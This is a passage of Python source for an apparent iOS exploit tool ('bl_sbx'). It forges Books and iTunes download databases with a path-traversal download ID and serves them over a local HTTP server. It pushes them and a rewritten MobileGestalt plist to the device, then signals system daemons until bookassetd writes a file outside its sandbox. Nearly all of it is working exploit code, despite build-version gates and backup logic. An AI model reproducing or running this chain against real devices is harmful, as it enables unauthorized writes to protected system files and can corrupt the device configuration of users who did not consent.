) -> dict:
    target = validate_target_path(target_path)
    plist_path = validate_media_plist_path(media_plist_path)
    url = validate_zurl(zurl)
    zassetpath = target + ".zassetpath"
    zdownloadid = build_traversal_download_id(target)
    metadata_uuid = str(uuid.uuid4())
    metadata_plist = plistlib.dumps(
        {
            "NSStoreType": "SQLite",
            "NSStoreModelVersionIdentifiers": [
                "BLDownloadInfo",
                "BLDownloadPolicyInfo",
            ],
            "NSPersistenceFrameworkVersion": 1200,
            "NSStoreModelVersionHashesVersion": 3,
        },
        fmt=plistlib.FMT_BINARY,
        sort_keys=True,
    )
    model_cache = plistlib.dumps({}, fmt=plistlib.FMT_BINARY, sort_keys=True)
    now = time.time()
    path = Path(db_path)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.unlink(missing_ok=True)
    connection = sqlite3.connect(str(path))
    try:
        connection.executescript(_BLDB_SCHEMA)
        cursor = connection.cursor()
        cursor.executemany(
            "INSERT INTO Z_PRIMARYKEY (Z_ENT, Z_NAME, Z_SUPER, Z_MAX) "
            "VALUES (?, ?, ?, ?)",
            [(1, "BLDownloadInfo", 0, 1), (2, "BLDownloadPolicyInfo", 0, 0)],
        )
        cursor.execute(
            "INSERT INTO Z_METADATA (Z_VERSION, Z_UUID, Z_PLIST) VALUES (?, ?, ?)",
            (1, metadata_uuid, sqlite3.Binary(metadata_plist)),
        )
        cursor.execute(
            "INSERT INTO Z_MODELCACHE (Z_CONTENT) VALUES (?)",
            (sqlite3.Binary(model_cache),),
        )
        cursor.execute(
            """
            INSERT INTO ZBLDOWNLOADINFO (
                Z_PK, Z_ENT, Z_OPT, ZACCOUNTIDENTIFIER, ZCLEANUPPENDING,
                ZFAMILYACCOUNTIDENTIFIER, ZISAUTOMATICDOWNLOAD,
                ZISLOCALCACHESERVER, ZISPURCHASE, ZISRESTORE, ZISSAMPLE,
                ZISZIPSTREAMABLE, ZNUMBEROFBYTESTOHASH, ZPERSISTENTIDENTIFIER,
                ZPUBLICATIONVERSION, ZSERVERNUMBEROFBYTESTOHASH, ZSIZE, ZSTATE,
                ZSTOREIDENTIFIER, ZSTOREPLAYLISTIDENTIFIER, ZLASTSTATECHANGETIME,
                ZPURCHASEDATE, ZSTARTTIME, ZARTISTNAME, ZARTWORKPATH, ZASSETPATH,
                ZBUYPARAMETERS, ZCANCELDOWNLOADURL, ZCLIENTIDENTIFIER,
                ZCOLLECTIONARTISTNAME, ZCOLLECTIONTITLE, ZDOWNLOADID,
                ZDOWNLOADKEY, ZENCRYPTIONKEY, ZEPUBRIGHTSPATH, ZFILEEXTENSION,
                ZGENRE, ZHASHTYPE, ZKIND, ZMD5HASHSTRINGS, ZORIGINALURL,
                ZPERMLINK, ZPLISTPATH, ZSALT, ZSUBTITLE, ZTHUMBNAILIMAGEURL,
                ZTITLE, ZTRANSACTIONIDENTIFIER, ZURL, ZRACGUID, ZDPINFO,
                ZSINFDATA, ZFILEATTRIBUTES
            ) VALUES (
                ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?,
                ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?,
                ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?
            )
            """,
            (
                1, 1, 1, 0, 0,
                0, 0, 0, 0, 0, 0,
                0, 0, 0,
                0, 0, 0, 2,
                int(store_identifier), None, now,
                None, now, None, None, zassetpath,
                f"productType=PUB&price=0&salableAdamId={int(store_identifier)}"
                "&pricingParameters=PLUS",
                "", "com.apple.iBooks",
                "cleanroom", "MobileGestalt", zdownloadid,
                None, None, None, "epub",
                None, None, "ebook", None, None,
                None, plist_path, None, "MobileGestalt cache", None,
                "MobileGestalt cache", f"cleanroom-{int(store_identifier)}",
                url, None, None,
                None, sqlite3.Binary(metadata_plist),
            ),
        )
        connection.commit()
    finally:
        connection.close()
    return {
        "db_path": str(path),
        "target_path": target,
        "zassetpath": zassetpath,
        "zdownloadid": zdownloadid,
        "zplistpath": plist_path,
        "zurl": url,
        "store_identifier": int(store_identifier),
    }


def _write_placeholder_sidecars(db_path: Path) -> list[str]:
    paths = []
    for suffix in ("-shm", "-wal"):
        sidecar = Path(str(db_path) + suffix)
        sidecar.write_bytes(b"")
        paths.append(str(sidecar))
    return paths


class _QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, format, *args):
        log_message(f"http {self.address_string()} {format % args}")


class ArtifactHTTPServer:
    """Temporary HTTP server bound to one explicit host IP."""

    def __init__(self, directory: str | Path, bind_host: str, port: int = 0):
        self.directory = Path(directory)
        self.bind_host = validate_bind_host(bind_host)
        if not isinstance(port, int) or not 0 <= port <= 65535:
            raise ValidationError(f"HTTP port must be in 0..65535 (got {port!r})")
        self.requested_port = port
        self.httpd = None
        self.thread = None
        self.port = None

    def start(self) -> tuple[str, int]:
        if self.httpd is not None:
            raise DeviceOperationError("HTTP server already started")
        handler = functools.partial(_QuietHandler, directory=str(self.directory))
        try:
            self.httpd = ThreadingHTTPServer((self.bind_host, self.requested_port), handler)
        except OSError as exc:
            raise DeviceOperationError(
                f"unable to bind HTTP server to {self.bind_host}:{self.requested_port}: {exc}"
            ) from exc
        self.port = self.httpd.server_address[1]
        self.thread = threading.Thread(
            target=self.httpd.serve_forever,
            name="bl_sbx-http",
            daemon=True,
        )
        self.thread.start()
        return self.bind_host, int(self.port)

    def stop(self) -> None:
        if self.httpd is not None:
            try:
                self.httpd.shutdown()
                self.httpd.server_close()
            finally:
                self.httpd = None
        if self.thread is not None:
            self.thread.join(timeout=5)
            self.thread = None


def detect_host_ip() -> str:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect(("8.8.8.8", 80))
        return validate_bind_host(sock.getsockname()[0])
    except OSError as exc:
        raise ValidationError(
            "unable to detect host IP; pass --http-host explicitly"
        ) from exc
    finally:
        sock.close()


def prepare_artifacts(
    outdir: str | Path,
    *,
    book_uuid: str,
    host: str = "127.0.0.1",
    port: int = DEFAULT_PREPARE_PORT,
    target_path: str = DEFAULT_TARGET,
    media_root: str = DEFAULT_MEDIA_ROOT,
    zurl: str = DEFAULT_ZURL,
    build_version: str = DEFAULT_BUILD_VERSION,
    product_type: str = DEFAULT_PRODUCT_TYPE,
    product_version: str | None = None,
    mobilegestalt_path: str | Path | None = None,
) -> dict:
    validate_book_uuid(book_uuid)
    target = validate_target_path(target_path)
    warnings = check_safety_gates(build_version, product_version)
    bind_host = validate_bind_host(host)
    if not isinstance(port, int) or not 1 <= port <= 65535:
        raise ValidationError(f"prepare HTTP port must be in 1..65535 (got {port!r})")
    server_url = make_server_url(bind_host, port)
    media_root_norm = media_root.rstrip("/")
    if not media_root_norm.startswith("/"):
        raise ValidationError("media root must be an absolute path")
    media_plist_path = f"{media_root_norm}/com.apple.MobileGestalt.plist"
    validate_media_plist_path(media_plist_path)

    out = Path(outdir)
    if out.exists() and not out.is_dir():
        raise ValidationError(f"prepare output {out} exists and is not a directory")
    out.mkdir(parents=True, exist_ok=True)

    downloads_db = out / "downloads.28.sqlitedb"
    template_info = create_downloads_template(downloads_db)
    asset_rows = patch_downloads_db(downloads_db, book_uuid, server_url)
    download_sidecars = _write_placeholder_sidecars(downloads_db)

    bldb_path = out / "BLDatabaseManager.sqlite"
    bldb_info = build_bldb_database(
        bldb_path, target, media_plist_path, zurl=zurl
    )
    bldb_sidecars = _write_placeholder_sidecars(bldb_path)

    itunes_path = out / "iTunesMetadata.plist"
    itunes_metadata = build_itunes_metadata()
    _write_plist(itunes_path, itunes_metadata)

    mg_out = out / "com.apple.MobileGestalt.plist"
    if mobilegestalt_path is not None:
        mg_info = rewrite_mobilegestalt(
            mobilegestalt_path, mg_out, build_version, product_type
        )
    else:
        mg_info = make_template_mobilegestalt(mg_out, build_version, product_type)

    plan = {
        "ok": True,
        "mode": "prepare",
        "technique": (
            "bl_sbx: itunesstored downloads.28.sqlitedb asset trust -> "
            "bookassetd BLDatabaseManager.sqlite -> mobile-owned file write"
        ),
        "book_uuid": book_uuid,
        "target_path": target,
        "media_root": media_root_norm,
        "media_plist_path": media_plist_path,
        "server_url": server_url,
        "http_bind": {"host": bind_host, "port": port},
        "build_version": build_version,
        "product_type": product_type,
        "product_version": product_version,
        "warnings": warnings,
        "download_ids": template_info["download_ids"],
        "asset_rows": asset_rows,
        "bldb": bldb_info,
        "mobilegestalt": mg_info,
        "iTunesMetadata": itunes_metadata,
        "files": {
            "downloads_db": str(downloads_db),
            "downloads_sidecars": download_sidecars,
            "bldb": str(bldb_path),
            "bldb_sidecars": bldb_sidecars,
            "itunes_metadata": str(itunes_path),
            "mobilegestalt": str(mg_out),
            "plan": str(out / "plan.json"),
        },
    }
    _atomic_write_bytes(
        out / "plan.json",
        (json.dumps(plan, indent=2, sort_keys=True) + "\n").encode("utf-8"),
    )
    return plan


def build_device_plan(args: argparse.Namespace) -> dict:
    target = validate_target_path(args.target)
    book_uuid = args.book_uuid
    if book_uuid:
        validate_book_uuid(book_uuid)
    bind_host = args.http_host or None
    if bind_host:
        validate_bind_host(bind_host)
    return {
        "ok": True,
        "mode": "device-dry-run",
        "device_connection_performed": False,
        "technique": (
            "bl_sbx: itunesstored downloads.28.sqlitedb asset trust -> "
            "bookassetd BLDatabaseManager.sqlite -> mobile-owned file write"
        ),
        "udid": args.udid,
        "book_uuid": book_uuid or "auto-discover-from-syslog",
        "target_path": target,
        "mobilegestalt_input": str(args.mobilegestalt) if args.mobilegestalt else None,
        "http_bind": {
            "host": bind_host or "auto-detected-host-ip",
            "port": args.http_port,
        },
        "media_root": args.media_root,
        "respring": bool(args.respring),
        "signals": {
            "SIGKILL": DARWIN_SIGKILL,
            "SIGSTOP": DARWIN_SIGSTOP,
            "SIGCONT": DARWIN_SIGCONT,
            "platform": "Darwin (device)",
        },
        "timeouts": {
            "uuid": clamp_timeout(
                args.uuid_timeout, 60.0, MAX_UUID_TIMEOUT, "uuid timeout"
            ),
            "failure": clamp_timeout(
                args.failure_timeout, 30.0, MAX_FAILURE_TIMEOUT, "failure timeout"
            ),
            "success": clamp_timeout(
                args.success_timeout, 90.0, MAX_SUCCESS_TIMEOUT, "success timeout"
            ),
            "tunnel": clamp_timeout(
                args.tunnel_timeout, 30.0, MAX_TUNNEL_TIMEOUT, "tunnel timeout"
            ),
        },
        "safety_gates": [
            f"refuse unless BuildVersion < {FIRST_PATCHED_BUILD}",
            "warn on iOS 18.7.5+ / 26.2+ per upstream support table",
            "validate MobileGestalt CacheVersion and ThinningProductType before push",
            "back up original DB/plist locally and on-device, restore on failure",
            "HTTP server bound to explicit host/tunnel IP only",
        ],
        "steps": [
            "connect lockdown and read BuildVersion/ProductType/ProductVersion",
            "validate MobileGestalt plist against device identity",
            "start RSD tunnel unless --rsd is supplied; connect DVT ProcessControl",
            "discover bookassetd SystemGroup UUID from syslog or --book-uuid",
            "build fresh BLDatabaseManager.sqlite and downloads.28.sqlitedb",
            "start local HTTP server bound to the chosen host IP only",
            "back up Media downloads DB and Media MobileGestalt plist locally and on-device",
            "SIGSTOP bookassetd (17), SIGKILL Books (9)",
            "push MobileGestalt plist and patched downloads.28.sqlitedb* via AFC to Media",
            "SIGKILL itunesstored (9); wait bounded for itunesstored failure marker",
            "SIGKILL bookassetd and Books, relaunch com.apple.iBooks",
            "wait bounded for bookassetd success marker",
            "SIGKILL bookassetd; optional respring only with --respring",
            "on any failure restore backups and SIGCONT stopped bookassetd",
            "always stop HTTP server and terminate tunnel",
        ],
        "requires_yes": True,
    }


def syslog_entry_filename(entry: object) -> str:
    if isinstance(entry, dict):
        value = entry.get("filename", entry.get("file", ""))
    else:
        value = getattr(entry, "filename", getattr(entry, "file", ""))
    if isinstance(value, bytes):
        value = value.decode("utf-8", "replace")
    return str(value or "")


def syslog_entry_message(entry: object) -> str:
    if isinstance(entry, dict):
        value = entry.get("message", "")
    else:
        value = getattr(entry, "message", "")
    if isinstance(value, bytes):
        value = value.decode("utf-8", "replace")
    return str(value or "")


def is_uuid_syslog_entry(entry: object) -> bool:
    if posixpath.basename(syslog_entry_filename(entry)) != "bookassetd":
        return False
    return "/Documents/BLDownloads/" in syslog_entry_message(entry)


def parse_book_uuid_from_syslog(entry: object) -> str:
    message = syslog_entry_message(entry)
    marker = "/var/containers/Shared/SystemGroup/"
    if marker not in message:
        raise ValidationError("syslog line does not contain SystemGroup marker")
    remainder = message.split(marker, 1)[1]
    if "/Documents/BLDownloads" not in remainder:
        raise ValidationError("syslog line does not contain BLDownloads marker")
    raw = remainder.split("/Documents/BLDownloads", 1)[0]
    return validate_book_uuid(raw.strip())


def is_install_failure_entry(entry: object) -> bool:
    if posixpath.basename(syslog_entry_filename(entry)) != "itunesstored":
        return False
    return bool(FAILURE_MARKER_RE.search(syslog_entry_message(entry)))


def is_install_success_entry(entry: object) -> bool:
    if posixpath.basename(syslog_entry_filename(entry)) != "bookassetd":
        return False
    return SUCCESS_MARKER in syslog_entry_message(entry)


def wait_for_syslog_line(
    syslog_factory,
    predicate,
    timeout: float,
    label: str,
    *,
    log=log_message,
):
    """Wait for a matching syslog entry with a hard wall-clock timeout."""
    if timeout <= 0:
        raise ValidationError("syslog timeout must be positive")
    results: queue.Queue = queue.Queue()
    stop_event = threading.Event()
    generator_box: dict[str, object] = {}

    def reader():
        try:
            generator = syslog_factory()
            generator_box["generator"] = generator
            for entry in generator:
                if stop_event.is_set():
                    break
                results.put(("entry", entry))
        except Exception as exc:
            if not stop_event.is_set():
                results.put(("error", exc))
        finally:
            results.put(("done", None))

    thread = threading.Thread(
        target=reader, name=f"bl_sbx-syslog-{label}", daemon=True
    )
    thread.start()
    deadline = time.monotonic() + timeout
    log(f"waiting up to {timeout:.1f}s for syslog marker: {label}")

    def close_generator():
        stop_event.set()
        generator = generator_box.get("generator")
        closer = getattr(generator, "close", None)
        if callable(closer):
            try:
                closer()
            except Exception:
                pass

    try:
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise SyslogTimeoutError(
                    f"timed out after {timeout:.1f}s waiting for {label}"
                )
            try:
                kind, payload = results.get(timeout=min(remaining, 0.25))
            except queue.Empty:
                continue
            if kind == "entry":
                if predicate(payload):
                    close_generator()
                    return payload
            elif kind == "error":
                raise DeviceOperationError(
                    f"syslog stream failed while waiting for {label}: {payload}"
                )
            elif kind == "done":
                raise DeviceOperationError(
                    f"syslog stream ended before {label} was observed"
                )
    finally:
        close_generator()


def discover_book_uuid(
    launch_books,
    syslog_factory,
    timeout: float,
    *,
    log=log_message,
) -> str:
    log("launching Books (com.apple.iBooks) to discover bookassetd UUID")
    launch_books()
    log("open Books and download a book to emit /Documents/BLDownloads/ syslog")
    entry = wait_for_syslog_line(
        syslog_factory,
        is_uuid_syslog_entry,
        timeout,
        "bookassetd /Documents/BLDownloads/ marker",
        log=log,
    )
    book_uuid = parse_book_uuid_from_syslog(entry)
    log(f"discovered bookassetd SystemGroup UUID: {book_uuid}")
    return book_uuid


def find_process_pid(process_list: object, name: str) -> int | None:
    payload = process_list
    if isinstance(process_list, dict) and "Payload" in process_list:
        payload = process_list["Payload"]
    items = []
    if isinstance(payload, dict):
        items = list(payload.items())
    elif isinstance(payload, list):
        for item in payload:
            if isinstance(item, dict):
                items.append((item.get("pid"), item))
    for pid, info in items:
        if isinstance(info, dict):
            candidate = (
                info.get("ProcessName")
                or info.get("Name")
                or info.get("path")
                or ""
            )
        else:
            candidate = info or ""
        candidate = str(candidate)
        if candidate == name or posixpath.basename(candidate) == name:
            try:
                return int(pid)
            except (TypeError, ValueError):
                continue
    return None


def darwin_signal_number(name: str) -> int:
    mapping = {
        "SIGKILL": DARWIN_SIGKILL,
        "SIGSTOP": DARWIN_SIGSTOP,
        "SIGCONT": DARWIN_SIGCONT,
    }
    try:
        return mapping[name]
    except KeyError as exc:
        raise ValidationError(f"unsupported Darwin signal {name!r}") from exc


def _is_not_found_error(exc: Exception) -> bool:
    text = str(exc).lower()
    return any(
        token in text
        for token in (
            "no such file",
            "not found",
            "does not exist",
            "enoent",
            "missing",
        )
    )


def afc_push(afc, local_path: str | Path, remote_path: str) -> object:
    if hasattr(afc, "push"):
        try:
            return afc.push(str(local_path), remote_path)
        except TypeError:
            return afc.push(remote_path, str(local_path))
    if hasattr(afc, "set_file_contents"):
        return afc.set_file_contents(remote_path, Path(local_path).read_bytes())
    raise DeviceOperationError("AFC service has no push/set_file_contents method")


def afc_pull(afc, remote_path: str, local_path: str | Path) -> object:
    target = Path(local_path)
    target.parent.mkdir(parents=True, exist_ok=True)
    if hasattr(afc, "pull"):
        try:
            result = afc.pull(remote_path, str(target))
        except TypeError:
            result = afc.pull(str(target), remote_path)
        if not target.exists():
            raise DeviceOperationError(
                f"AFC pull reported success but {target} was not created"
            )
        return result
    if hasattr(afc, "get_file_contents"):
        data = afc.get_file_contents(remote_path)
        if isinstance(data, str):
            data = data.encode("utf-8")
        target.write_bytes(data)
        return None
    raise DeviceOperationError("AFC service has no pull/get_file_contents method")


def afc_mkdir(afc, remote_path: str) -> None:
    method = getattr(afc, "mkdir", None)
    if not callable(method):
        return
    try:
        method(remote_path)
    except Exception as exc:
        if "exist" not in str(exc).lower():
            raise


def afc_remove(afc, remote_path: str) -> None:
    for attr in ("rm", "remove", "unlink"):
        method = getattr(afc, attr, None)
        if callable(method):
            try:
                method(remote_path)
            except Exception as exc:
                if not _is_not_found_error(exc):
                    raise
            return


def backup_remote_files(
    afc,
    remote_paths: list[str],
    local_backup_dir: str | Path,
    device_backup_dir: str,
    *,
    log=log_message,
) -> list[dict]:
    local_dir = Path(local_backup_dir)
    local_dir.mkdir(parents=True, exist_ok=True)
    afc_mkdir(afc, device_backup_dir)
    records = []
    for remote in remote_paths:
        safe_name = remote.replace("/", "__")
        local_path = local_dir / safe_name
        local_path.unlink(missing_ok=True)
        existed = True
        try:
            afc_pull(afc, remote, local_path)
        except Exception as exc:
            if _is_not_found_error(exc):
                existed = False
                local_path.unlink(missing_ok=True)
            else:
                raise DeviceOperationError(
                    f"failed to back up {remote} from device: {exc}"
                ) from exc
        if existed:
            device_path = f"{device_backup_dir.rstrip('/')}/{safe_name}"
            try:
                afc_push(afc, local_path, device_path)
            except Exception as exc:
                raise DeviceOperationError(
                    f"failed to write on-device backup {device_path}: {exc}"
                ) from exc
            log(f"backed up {remote} locally and on-device ({device_path})")
            records.append(
                {
                    "remote": remote,
                    "local": str(local_path),
                    "device_backup": device_path,
                    "existed": True,
                }
            )
        else:
            log(f"no existing remote file to back up: {remote}")
            records.append(
                {
                    "remote": remote,
                    "local": None,
                    "device_backup": None,
                    "existed": False,
                }
            )
    return records


def restore_backups(afc, records: list[dict], *, log=log_message) -> list[str]:
    errors = []
    for record in records:
        remote = record["remote"]
        try:
            if record.get("existed") and record.get("local"):
                local_path = Path(record["local"])
                if not local_path.is_file():
                    raise DeviceOperationError(
                        f"local backup missing: {local_path}"
                    )
                afc_push(afc, local_path, remote)
                log(f"restored {remote} from local backup")
            else:
                afc_remove(afc, remote)
                log(f"removed newly-created remote file {remote}")
        except Exception as exc:
            message = f"restore failed for {remote}: {exc}"
            log(message)
            errors.append(message)
    return errors


def load_device_modules(importer=None):
    if importer is None:
        importer = importlib.import_module
    try:
        lockdown_mod = importer("pymobiledevice3.lockdown")
        afc_mod = importer("pymobiledevice3.services.afc")
        os_trace_mod = importer("pymobiledevice3.services.os_trace")
        dvt_mod = importer("pymobiledevice3.services.dvt.dvt_secure_socket_proxy")
        process_mod = importer(
            "pymobiledevice3.services.dvt.instruments.process_control"
        )
        rsd_mod = importer("pymobiledevice3.remote.remote_service_discovery")
        return SimpleNamespace(
            create_using_usbmux=lockdown_mod.create_using_usbmux,
            AfcService=afc_mod.AfcService,
            OsTraceService=os_trace_mod.OsTraceService,
            DvtSecureSocketProxyService=dvt_mod.DvtSecureSocketProxyService,
            ProcessControl=process_mod.ProcessControl,
            RemoteServiceDiscoveryService=rsd_mod.RemoteServiceDiscoveryService,
        )
    except (ImportError, ModuleNotFoundError, AttributeError) as exc:
        raise DeviceDependencyError(
            "pymobiledevice3 is required for device mode; install it with "
            "`python3 -m pip install pymobiledevice3` (or use --prepare DIR "
            "for host-only artifact generation)"
        ) from exc


def parse_rsd_endpoint(value: str) -> tuple[str, int]:
    if not isinstance(value, str) or not value:
        raise ValidationError("--rsd must be HOST:PORT")
    if value.startswith("["):
        end = value.find("]")
        if end < 0 or end + 1 >= len(value) or value[end + 1] != ":":
            raise ValidationError("--rsd IPv6 form must be [ADDR]:PORT")
        host = value[1:end]
        port_text = value[end + 2 :]
    else:
        if ":" not in value:
            raise ValidationError("--rsd must be HOST:PORT")
        host, port_text = value.rsplit(":", 1)
    if not host:
        raise ValidationError("--rsd host is empty")
    try:
        port = int(port_text)
    except ValueError as exc:
        raise ValidationError("--rsd port must be an integer") from exc
    if not 1 <= port <= 65535:
        raise ValidationError("--rsd port must be in 1..65535")
    return host, port


class TunnelHandle:
    def __init__(self, process: subprocess.Popen, address: str, port: int):
        self.process = process
        self.address = address
        self.port = port

    def stop(self, *, log=log_message) -> None:
        process = self.process
        if process.poll() is not None:
            return
        log(f"terminating tunnel process pid {process.pid}")
        try:
            process.terminate()
            process.wait(timeout=5)
        except Exception:
            try:
                process.kill()
                process.wait(timeout=5)
            except Exception:
                pass


def start_tunnel(udid: str | None, timeout: float, *, log=log_message) -> TunnelHandle:
    pmd3 = shutil.which("pymobiledevice3")
    if not pmd3:
        raise DeviceDependencyError(
            "pymobiledevice3 CLI not found; install pymobiledevice3 or pass "
            "--rsd HOST:PORT for an existing tunnel"
        )
    command = [pmd3, "lockdown", "start-tunnel", "--script-mode"]
    if udid:
        command += ["--udid", udid]
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        sudo = shutil.which("sudo")
        if sudo:
            command = [sudo] + command
        else:
            log("warning: not root and sudo not found; tunnel may require admin")
    log("starting RSD tunnel: " + " ".join(command))
    try:
        process = subprocess.Popen(
            command,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1,
        )
    except OSError as exc:
        raise DeviceOperationError(f"failed to start tunnel: {exc}") from exc
    lines: queue.Queue = queue.Queue()
    stderr_lines: list[str] = []

    def read_stdout():
        try:
            for line in process.stdout:
                lines.put(line)
        finally:
            lines.put(None)

    def read_stderr():
        try:
            for line in process.stderr:
                stderr_lines.append(line)
        except Exception:
            pass

    threading.Thread(target=read_stdout, daemon=True).start()
    threading.Thread(target=read_stderr, daemon=True).start()
    deadline = time.monotonic() + timeout
    endpoint = None
    while time.monotonic() < deadline:
        if process.poll() is not None:
            time.sleep(0.1)
            detail = "".join(stderr_lines).strip() or "no stderr output"
            raise DeviceOperationError(
                f"tunnel process exited early ({process.returncode}): {detail}"
            )
        try:
            line = lines.get(timeout=min(0.25, max(0.01, deadline - time.monotonic())))
        except queue.Empty:
            continue
        if line is None:
            continue
        match = re.match(r"^\s*(\S+)\s+(\d+)\s*$", line)
        if match:
            endpoint = (match.group(1), int(match.group(2)))
            break
    if endpoint is None:
        try:
            process.terminate()
            process.wait(timeout=5)
        except Exception:
            pass
        detail = "".join(stderr_lines).strip()
        raise DeviceOperationError(
            f"timed out after {timeout:.1f}s starting tunnel"
            + (f": {detail}" if detail else "")
        )
    log(f"RSD tunnel ready at {endpoint[0]}:{endpoint[1]}")
    return TunnelHandle(process, endpoint[0], endpoint[1])


def connect_lockdown(modules, udid: str | None, *, log=log_message):
    try:
        if udid:
            lockdown = modules.create_using_usbmux(serial=udid)
        else:
            lockdown = modules.create_using_usbmux()
    except Exception as exc:
        raise DeviceOperationError(
            f"failed to connect to device via usbmux: {exc}"
        ) from exc
    log("connected to device lockdown service")
    return lockdown


def _lockdown_value(lockdown, key: str, attr: str | None = None):
    getter = getattr(lockdown, "get_value", None)
    if callable(getter):
        try:
            value = getter(key=key)
            if value is not None:
                return value
        except Exception:
            try:
                value = getter(key)
                if value is not None:
                    return value
            except Exception:
                pass
    if attr and hasattr(lockdown, attr):
        return getattr(lockdown, attr)
    return None


def get_device_info(lockdown) -> dict:
    info = {
        "MarketingName": _lockdown_value(lockdown, "MarketingName", "marketing_name"),
        "BuildVersion": _lockdown_value(lockdown, "BuildVersion", "build_version"),
        "ProductType": _lockdown_value(lockdown, "ProductType", "product_type"),
        "ProductVersion": _lockdown_value(
            lockdown, "ProductVersion", "product_version"
        ),
    }
    if not info["BuildVersion"] or not info["ProductType"]:
        raise DeviceOperationError(
            "device did not report BuildVersion and ProductType; is it unlocked?"
        )
    return info


def process_signal(pc, pid: int, sig: int) -> object:
    for attr in ("signal", "send_signal"):
        method = getattr(pc, attr, None)
        if callable(method):
            return method(pid, sig)
    if sig == DARWIN_SIGKILL:
        method = getattr(pc, "kill", None)
        if callable(method):
            return method(pid)
    raise DeviceOperationError(
        f"ProcessControl cannot send Darwin signal {sig} to pid {pid}"
    )


def _signal_named_process(
    os_trace,
    pc,
    name: str,
    sig: int,
    *,
    log=log_message,
) -> int | None:
    try:
        process_list = os_trace.get_pid_list()
    except Exception as exc:
        raise DeviceOperationError(
            f"failed to list device processes: {exc}"
        ) from exc
    pid = find_process_pid(process_list, name)
    if pid is None:
        log(f"process {name} not currently running; skipping signal {sig}")
        return None
    log(f"sending Darwin signal {sig} to {name} pid {pid}")
    process_signal(pc, pid, sig)
    return pid


def _device_flow(
    *,
    modules,
    service_provider,
    pc,
    args,
    device_info: dict,
    target: str,
    bind_host: str,
    timeouts: dict,
    workdir: Path,
    stamp: str,
    warnings: list[str],
    log=log_message,
) -> dict:
    afc = modules.AfcService(lockdown=service_provider)
    os_trace = modules.OsTraceService(lockdown=service_provider)

    def syslog_factory():
        return modules.OsTraceService(lockdown=service_provider).syslog()

    def launch_books():
        try:
            pc.launch("com.apple.iBooks")
        except Exception as exc:
            raise DeviceOperationError(f"failed to launch Books: {exc}") from exc

    book_uuid = args.book_uuid
    if book_uuid:
        validate_book_uuid(book_uuid)
        log(f"using explicit bookassetd SystemGroup UUID: {book_uuid}")
    else:
        book_uuid = discover_book_uuid(
            launch_books,
            syslog_factory,
            timeouts["uuid"],
            log=log,
        )

    media_root = str(args.media_root).rstrip("/")
    if not media_root.startswith("/"):
        raise ValidationError("--media-root must be an absolute path")
    media_plist_path = f"{media_root}/com.apple.MobileGestalt.plist"
    validate_media_plist_path(media_plist_path)

    server_dir = workdir / "server"
    server_dir.mkdir(parents=True, exist_ok=True)
    bldb_path = server_dir / "BLDatabaseManager.sqlite"
    bldb_info = build_bldb_database(
        bldb_path, target, media_plist_path, zurl=args.zurl
    )
    _write_placeholder_sidecars(bldb_path)
    server = ArtifactHTTPServer(server_dir, bind_host, args.http_port)
    actual_host, actual_port = server.start()
    log(f"serving artifacts on http://{actual_host}:{actual_port}/ (bound host only)")
    try:
        server_url = make_server_url(bind_host, actual_port)
        downloads_db = workdir / "downloads.28.sqlitedb"
        template_info = create_downloads_template(downloads_db)
        asset_rows = patch_downloads_db(downloads_db, book_uuid, server_url)
        _write_placeholder_sidecars(downloads_db)
        mg_work = workdir / "com.apple.MobileGestalt.plist"
        mg_info = rewrite_mobilegestalt(
            args.mobilegestalt,
            mg_work,
            device_info["BuildVersion"],
            device_info["ProductType"],
        )
        itunes_work = workdir / "iTunesMetadata.plist"
        _write_plist(itunes_work, build_itunes_metadata())

        remote_paths = [
            "Downloads/downloads.28.sqlitedb",
            "Downloads/downloads.28.sqlitedb-shm",
            "Downloads/downloads.28.sqlitedb-wal",
            "com.apple.MobileGestalt.plist",
        ]
        device_backup_dir = f"bl_sbx_backup_{stamp}"
        backup_records = backup_remote_files(
            afc,
            remote_paths,
            workdir / "backup",
            device_backup_dir,
            log=log,
        )

        modified = False
        stopped = False
        try:
            _signal_named_process(
                os_trace, pc, "bookassetd", DARWIN_SIGSTOP, log=log
            )
            stopped = True
            _signal_named_process(
                os_trace, pc, "Books", DARWIN_SIGKILL, log=log
            )

            log("uploading MobileGestalt plist via AFC to Media")
            afc_push(afc, mg_work, "com.apple.MobileGestalt.plist")
            modified = True

            log("uploading patched downloads.28.sqlitedb and sidecars via AFC")
            for suffix in ("", "-shm", "-wal"):
                afc_push(
                    afc,
                    Path(str(downloads_db) + suffix),
                    f"Downloads/downloads.28.sqlitedb{suffix}",
                )

            _signal_named_process(
                os_trace, pc, "itunesstored", DARWIN_SIGKILL, log=log
            )
            wait_for_syslog_line(
                syslog_factory,
                is_install_failure_entry,
                timeouts["failure"],
                "itunesstored install failure marker",
                log=log,
            )

            _signal_named_process(
                os_trace, pc, "bookassetd", DARWIN_SIGKILL, log=log
            )
            _signal_named_process(
                os_trace, pc, "Books", DARWIN_SIGKILL, log=log
            )
            stopped = False
            log("relaunching Books (com.apple.iBooks)")
            launch_books()
            wait_for_syslog_line(
                syslog_factory,
                is_install_success_entry,
                timeouts["success"],
                "bookassetd success marker",
                log=log,
            )
            _signal_named_process(
                os_trace, pc, "bookassetd", DARWIN_SIGKILL, log=log
            )
            if args.respring:
                log("respring requested; killing backboardd")
                _signal_named_process(
                    os_trace, pc, "backboardd", DARWIN_SIGKILL, log=log
                )
            else:
                log("respring skipped (pass --respring to enable)")
            result = {
                "ok": True,
                "mode": "device",
                "device": device_info,
                "book_uuid": book_uuid,
                "target_path": target,
                "server_url": server_url,
                "http_bind": {"host": actual_host, "port": actual_port},
                "download_ids": template_info["download_ids"],
                "asset_rows": asset_rows,
                "bldb": bldb_info,
                "mobilegestalt": mg_info,
                "warnings": warnings,
                "backup": {
                    "local_dir": str(workdir / "backup"),
                    "device_dir": device_backup_dir,
                    "records": backup_records,
                },
                "respring": bool(args.respring),
            }
            log("bl_sbx device chain completed")
            return result
        except BaseException:
            if modified:
